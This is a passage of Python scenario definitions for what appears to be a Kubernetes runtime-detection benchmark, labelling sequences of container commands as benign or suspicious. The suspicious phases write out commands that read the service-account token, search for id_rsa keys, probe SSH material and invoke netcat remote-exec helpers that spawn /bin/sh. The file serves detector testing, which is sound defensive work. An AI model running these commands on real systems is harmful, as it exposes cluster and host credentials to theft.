                {"name": "idle_a", "role": "background", "command": "sleep 6", "sleep_after_s": 1.0},
                {"name": "health_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 3.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "audit_token", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "audit_api", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.5},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_fetch", "role": "post", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true"},
            ],
            "detection_window": 18.0,
        },
        {
            "scenario_id": "ops-control-plane-refresh-trace",
            "label": "benign",
            "family": "context_sensitive",
            "subfamily": "long_idle_expected_control_plane_refresh_context",
            "benchmark_block": "macro_value",
            "pod_labels": {
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
            },
            "phases": [
                {"name": "discover_sa", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "api_refresh", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.0},
                {"name": "readyz_refresh", "role": "attack", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_port_probe", "role": "post", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true"},
            ],
            "detection_window": 18.0,
        },
        {
            "scenario_id": "webapp-control-plane-refresh-trace",
            "label": "suspicious",
            "family": "context_sensitive",
            "subfamily": "long_idle_unexpected_control_plane_refresh_context",
            "benchmark_block": "macro_value",
            "attack_tolerance_s": 1.5,
            "pod_labels": {
                "thesis.role": "webapp",
                "thesis.lifecycle": "steady",
            },
            "phases": [
                {"name": "boot_etc", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "boot_host", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_a", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "health_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "idle_b", "role": "background", "command": "sleep 5", "sleep_after_s": 1.0},
                {"name": "api_refresh", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.5},
                {"name": "readyz_refresh", "role": "attack", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 18.0,
        },
        {
            "scenario_id": "read-shadow",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "host_credentials",
            "benchmark_block": "falco_strong",
            "runner": run_escape,
        },
        {
            "scenario_id": "read-sa-token",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_credentials",
            "phases": [
                {"name": "boot_shell", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "idle_a", "role": "background", "command": "sleep 3", "sleep_after_s": 0.5},
                {
                    "name": "token_read",
                    "role": "attack",
                    "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true",
                    "sleep_after_s": 0.5,
                },
                {
                    "name": "token_head",
                    "role": "attack",
                    "command": "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true",
                    "sleep_after_s": 0.5,
                },
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "read-sa-token-head",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_credentials",
            "phases": [
                {"name": "boot_shell", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "idle_a", "role": "background", "command": "sleep 3", "sleep_after_s": 0.5},
                {
                    "name": "token_head",
                    "role": "attack",
                    "command": "head -c 32 /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true",
                    "sleep_after_s": 0.5,
                },
                {
                    "name": "token_read",
                    "role": "attack",
                    "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true",
                    "sleep_after_s": 0.5,
                },
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "probe-ssh-material",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_material_probe",
            "phases": [
                {"name": "boot_shell", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "idle_a", "role": "background", "command": "sleep 3", "sleep_after_s": 0.5},
                {
                    "name": "ssh_find",
                    "role": "attack",
                    "command": _ssh_find_with_fallback(),
                    "sleep_after_s": 0.5,
                },
                {
                    "name": "ssh_ls",
                    "role": "attack",
                    "command": _ssh_dir_probe_with_fallback(),
                    "sleep_after_s": 0.5,
                },
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "probe-ssh-directory",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_material_probe",
            "runner": run_ssh_directory_probe,
        },
        {
            "scenario_id": "probe-ssh-file",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_material_probe",
            "runner": run_ssh_file_probe,
        },
        {
            "scenario_id": "contact-k8s-api",
            "label": "suspicious",
            "family": "control_plane_access",
            "subfamily": "direct_api_contact",
            "benchmark_block": "falco_strong",
            "runner": run_direct_k8s_api_contact,
        },
        {
            "scenario_id": "netcat-rce",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "netcat_exec",
            "benchmark_block": "falco_strong",
            "runner": run_mining,
        },
        {
            "scenario_id": "netcat-rce-alt",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "netcat_exec_variant",
            "benchmark_block": "falco_strong",
            "runner": run_mining_alt,
        },
        {
            "scenario_id": "search-private-keys",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "host_secret_discovery",
            "benchmark_block": "falco_strong",
            "attack_tolerance_s": 1.5,
            "phases": [
                {
                    "name": "ssh_directory_probe",
                    "role": "attack",
                    "command": _ssh_dir_probe_with_fallback(),
                    "sleep_after_s": 1.0,
                },
                {
                    "name": "ssh_material_probe",
                    "role": "attack",
                    "command": _ssh_material_read_with_fallback(),
                    "sleep_after_s": 1.0,
                },
                {
                    "name": "search_private_keys",
                    "role": "attack",
                    "command": _ssh_find_with_fallback(),
                    "sleep_after_s": 1.5,
                },
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "token-recon-chain",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_recon_chain",
            "attack_tolerance_s": 1.5,
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.25},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 2.0},
                {"name": "post_idle", "role": "post", "command": "sleep 3", "sleep_after_s": 0.75},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "ssh-recon-chain",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_recon_chain",
            "attack_tolerance_s": 1.5,
            "phases": [
                {"name": "ssh_directory_probe", "role": "attack", "command": _ssh_dir_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "ssh_file_probe", "role": "attack", "command": _ssh_material_read_with_fallback(), "sleep_after_s": 1.0},
                {"name": "search_private_keys", "role": "attack", "command": "find / -name id_rsa >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 10.0,
        },
        {
            "scenario_id": "remote-exec-chain",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "staged_remote_exec",
            "attack_tolerance_s": 2.0,
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "probe_nc", "role": "background", "command": _netcat_probe_with_fallback(), "sleep_after_s": 1.0},
                {
                    "name": "remote_exec",
                    "role": "attack",
                    "command": _remote_exec_with_fallback("/bin/sh"),
                    "sleep_after_s": 1.25,
                },
                {
                    "name": "remote_exec_variant",
                    "role": "attack",
                    "command": _remote_exec_with_fallback("/bin/echo"),
                    "sleep_after_s": 1.25,
                },
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_marker", "role": "post", "command": "echo done >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "benign-background-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "mixed_background_trace",
            "phases": [
                {"name": "fs_inventory", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "identity_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true"},
            ],
            "detection_window": 10.0,
        },
        {
            "scenario_id": "benign-control-plane-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "control_plane_background_trace",
            "pod_labels": {
                "app": "ops-trace",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true"},
            ],
            "detection_window": 10.0,
        },
        {
            "scenario_id": "token-attack-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_trace_insertion",
            "attack_tolerance_s": 1.5,
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.5},
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
                {"name": "tmp_list", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "ssh-attack-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_trace_insertion",
            "attack_tolerance_s": 1.5,
            "phases": [
                {"name": "identity_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ssh_dir_list", "role": "attack", "command": _ssh_dir_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "ssh_auth_keys", "role": "attack", "command": _ssh_material_read_with_fallback(), "sleep_after_s": 1.0},
                {"name": "ssh_find_key", "role": "attack", "command": "find / -name id_rsa >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_idle", "role": "post", "command": "sleep 2", "sleep_after_s": 0.5},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "remote-exec-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "remote_exec_trace_insertion",
            "attack_tolerance_s": 2.0,
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "net_probe", "role": "background", "command": _netcat_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 1.25},
                {"name": "remote_exec_variant", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 1.25},
                {"name": "post_idle", "role": "post", "command": "sleep 4", "sleep_after_s": 1.0},
                {"name": "post_marker", "role": "post", "command": "echo done >/dev/null 2>&1 || true"},
            ],
            "detection_window": 16.0,
        },
        {
            "scenario_id": "benign-webapp-workload-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "webapp_background_trace",
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "sa_namespace", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch_repeat", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true"},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "benign-k8s-ops-workload-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "k8s_ops_background_trace",
            "pod_labels": {
                "app": "ops-workload",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe_repeat", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "token-attack-workload-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_workload_trace_insertion",
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.5},
                {"name": "tmp_list", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "post", "command": "cat /etc/hostname >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "ssh-attack-workload-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_workload_trace_insertion",
            "phases": [
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ssh_dir", "role": "attack", "command": _ssh_dir_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "ssh_auth_keys", "role": "attack", "command": _ssh_material_read_with_fallback(), "sleep_after_s": 1.0},
                {"name": "find_key", "role": "attack", "command": "find / -name id_rsa >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 12.0,
        },
        {
            "scenario_id": "remote-exec-workload-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "remote_exec_workload_trace_insertion",
            "attack_tolerance_s": 3.0,
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "net_probe", "role": "background", "command": _netcat_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 2.0},
                {"name": "remote_exec_confirm", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 2.0},
                {"name": "tmp_list", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "post_idle", "role": "post", "command": "sleep 6", "sleep_after_s": 0.5},
                {"name": "done_echo", "role": "post", "command": "echo done >/dev/null 2>&1 || true"},
            ],
            "detection_window": 22.0,
        },
        {
            "scenario_id": "benign-observability-workload-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "observability_background_trace",
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan_repeat", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_repeat", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch_repeat", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "benign-control-plane-workload-trace",
            "label": "benign",
            "family": "benign_workload_trace",
            "subfamily": "control_plane_ops_trace",
            "pod_labels": {
                "app": "control-plane-ops",
                "thesis.role": "ops",
                "thesis.lifecycle": "steady",
                "thesis.expected_control_plane_access": "true",
                "thesis.expected_k8s_credentials_access": "true",
            },
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "readyz_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "port_probe", "role": "background", "command": "nc -z 127.0.0.1 443 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_repeat", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "token-attack-late-workload-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "k8s_late_workload_trace_insertion",
            "phases": [
                {"name": "sa_list", "role": "background", "command": "ls /var/run/secrets/kubernetes.io/serviceaccount/ >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ca_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "namespace_read", "role": "background", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "version_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/version >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "readyz_probe", "role": "background", "command": "wget -T 2 -O - --no-check-certificate https://kubernetes.default.svc/readyz >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_presence", "role": "background", "command": "TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null || true); test -n \"$TOKEN\" >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "token_read", "role": "attack", "command": "cat /var/run/secrets/kubernetes.io/serviceaccount/token >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "api_contact", "role": "attack", "command": _k8s_api_contact_with_fallback(), "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_hostname", "role": "post", "command": "cat /etc/hostname >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "ssh-attack-late-workload-trace",
            "label": "suspicious",
            "family": "credential_access",
            "subfamily": "ssh_late_workload_trace_insertion",
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "web_fetch", "role": "background", "command": "wget -T 2 -O - http://example.com >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "root_list", "role": "background", "command": "ls /root >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "ssh_dir", "role": "attack", "command": _ssh_dir_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "ssh_auth_keys", "role": "attack", "command": _ssh_material_read_with_fallback(), "sleep_after_s": 1.0},
                {"name": "find_key", "role": "attack", "command": "find / -name id_rsa >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "post_tmp", "role": "post", "command": "ls /tmp >/dev/null 2>&1 || true"},
            ],
            "detection_window": 14.0,
        },
        {
            "scenario_id": "remote-exec-late-workload-trace",
            "label": "suspicious",
            "family": "remote_exec",
            "subfamily": "remote_exec_late_workload_trace_insertion",
            "attack_tolerance_s": 3.0,
            "phases": [
                {"name": "etc_list", "role": "background", "command": "ls /etc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "hostname_read", "role": "background", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_scan", "role": "background", "command": "find /tmp -maxdepth 1 >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "net_probe", "role": "background", "command": _netcat_probe_with_fallback(), "sleep_after_s": 1.0},
                {"name": "which_nc", "role": "background", "command": "which nc >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "tmp_list", "role": "background", "command": "ls /tmp >/dev/null 2>&1 || true", "sleep_after_s": 1.0},
                {"name": "remote_exec", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 2.0},
                {"name": "remote_exec_variant", "role": "attack", "command": _remote_exec_with_fallback("/bin/echo"), "sleep_after_s": 2.0},
                {"name": "remote_exec_confirm", "role": "attack", "command": _remote_exec_with_fallback("/bin/sh"), "sleep_after_s": 2.0},
                {"name": "post_hostname", "role": "post", "command": "cat /etc/hostname >/dev/null 2>&1 || true", "sleep_after_s": 2.0},
                {"name": "post_idle", "role": "post", "command": "sleep 6", "sleep_after_s": 0.5},
                {"name": "post_done", "role": "post", "command": "echo done >/dev/null 2>&1 || true"},
            ],
            "detection_window": 24.0,
        },
        {
            "scenario_id": "benign-ops-loop-trace",
            "label": "benign",
